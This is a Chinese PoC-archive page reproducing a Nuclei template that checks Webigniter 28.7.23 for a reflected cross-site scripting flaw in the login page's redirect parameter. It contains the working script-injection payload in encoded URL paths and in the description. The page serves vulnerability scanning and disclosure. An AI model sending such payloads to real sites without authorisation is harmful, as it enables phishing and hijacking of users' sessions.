---
title: 'webigniter-xss: Webigniter 28.7.23 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Webigniter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webigniter-xss.yaml
biupoc_url: https://poc.biu.life/ti/gFbZzCmK6BEaU1M2vd9wdSdNZVshxYW-QxRUsjFSo7t2O6ezBl_fYi1UnaBcqXqQSanvKszrjET_sbXaVnxKRG2os3Q_7XIn
references:
- https://www.exploit-db.com/exploits/51900
- https://www.vulncheck.com/advisories/webigniter-28723-cross-site-scripting-xss-in-user-creation-process
- https://www.cve.org/CVERecord?id=CVE-2023-53735
- https://nvd.nist.gov/vuln/detail/CVE-2023-53735
- https://access.redhat.com/security/cve/cve-2023-53735
- https://cve.imfht.com/detail/CVE-2023-53735?lang=en
- https://sploitus.com/exploit?id=PACKETSTORM:177220
- https://www.securityhome.eu/os//exploit.php?eid=72342840764f76ceac58e36.09239858
- https://opencve.ameos.net/cve/?vendor=webigniter&product=webigniter
---

# webigniter-xss: Webigniter 28.7.23 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gFbZzCmK6BEaU1M2vd9wdSdNZVshxYW-QxRUsjFSo7t2O6ezBl_fYi1UnaBcqXqQSanvKszrjET_sbXaVnxKRG2os3Q_7XIn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Webigniter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The value of the redirect request parameter is copied into the value of an HTML tag attribute which is encapsulated in double quotation marks. The payload ycsz3"><script>alert(1)</script>bn76w was submitted in the redirect parameter. This input was echoed unmodified in the application's response. By using this Java Script injection, the attacker can trick a lot of users into visiting his dangerous URL which is reflected on the login form, before they log in, warning them that there is a problem with the login

## PoC

```yaml
id: webigniter-xss

info:
  name: Webigniter 28.7.23 - Cross-Site Scripting
  author: theamanrawat
  severity: medium
  description: |
    The value of the redirect request parameter is copied into the value of an HTML tag attribute which is encapsulated in double quotation marks. The payload ycsz3"><script>alert(1)</script>bn76w was submitted in the redirect parameter. This input was echoed unmodified in the application's response. By using this Java Script injection, the attacker can trick a lot of users into visiting his dangerous URL which is reflected on the login form, before they log in, warning them that there is a problem with the login
  reference:
    - https://github.com/nu11secur1ty/CVE-nu11secur1ty/tree/main/vendors/WEBIGniter/2023/WEBIGniter-28.7.23-XSS-Reflected
    - https://webigniter.net
  metadata:
    verified: true
    max-request: 2
  tags: xss,webigniter,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/cms/login?redirect=cmsycsz3%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2fscript>bn76w'
      - '{{BaseURL}}/login?redirect=cmsycsz3%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2fscript>bn76w'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(document.domain)</script>"
          - "Webigniter"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100fe65b114bb8bfba53e5046e73c255624765609e4a482f90b6bbe556c5e5703900220282c64373aef0fb2734b24e11d87cf44298ce1a3dd94f4cf49cb9ddff54194b9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_webigniter-xss-webigniter-28-7-23-cross-site-scripting.yaml`](../../pocs/2025/2025_webigniter-xss-webigniter-28-7-23-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webigniter-xss.yaml
- https://www.exploit-db.com/exploits/51900
- https://www.vulncheck.com/advisories/webigniter-28723-cross-site-scripting-xss-in-user-creation-process
- https://www.cve.org/CVERecord?id=CVE-2023-53735
- https://nvd.nist.gov/vuln/detail/CVE-2023-53735
- https://access.redhat.com/security/cve/cve-2023-53735
- https://cve.imfht.com/detail/CVE-2023-53735?lang=en
- https://sploitus.com/exploit?id=PACKETSTORM:177220
- https://www.securityhome.eu/os//exploit.php?eid=72342840764f76ceac58e36.09239858
- https://opencve.ameos.net/cve/?vendor=webigniter&product=webigniter
